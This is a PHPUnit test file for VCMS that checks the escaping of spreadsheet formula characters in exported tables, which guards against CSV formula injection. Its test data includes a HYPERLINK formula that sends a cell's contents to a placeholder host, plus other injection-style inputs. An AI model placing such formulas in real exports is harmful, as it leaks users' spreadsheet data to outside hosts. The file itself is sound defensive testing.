<?php

/*
This file is part of VCMS.

VCMS is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

VCMS is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
GNU General Public License for more details.

You should have received a copy of the GNU General Public License
along with VCMS. If not, see <http://www.gnu.org/licenses/>.
*/

namespace vcms\tests;

use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;
use vcms\LibTable;

/*
* The exports are opened in spreadsheets, which run a cell that starts with a formula character
*/
final class LibTableTest extends TestCase
{
    /** @return array<string, array{bool|int|float|string|null, bool|int|float|string|null}> */
    public static function formulaProvider(): array
    {
        return [
            'formula' => ['=HYPERLINK("https://example.org/?"&A2;"x")', '\'=HYPERLINK("https://example.org/?"&A2;"x")'],
            'plus' => ['+1+1', '\'+1+1'],
            'minus' => ['-2+3', '\'-2+3'],
            'at' => ['@SUM(A1:A2)', '\'@SUM(A1:A2)'],
            'tab' => ["\t=1+1", "'\t=1+1"],
            'carriage return' => ["\r=1+1", "'\r=1+1"],
            'text' => ['Hauptstraße 1', 'Hauptstraße 1'],
            'formula character inside' => ['a=b', 'a=b'],
            'empty' => ['', ''],
            'null' => [null, null],
            'int' => [-5, -5],
            'float' => [1.5, 1.5],
            'bool' => [true, true],
            'negative number as text' => ['-5', '-5'],
            'positive number as text' => ['+49', '+49'],
            'date' => ['2026-12-10', '2026-12-10'],
        ];
    }

    #[DataProvider('formulaProvider')]
    public function testNeutralizeFormula(bool|int|float|string|null $value, bool|int|float|string|null $expected): void
    {
        $this->assertSame($expected, LibTable::neutralizeFormula($value));
    }
}
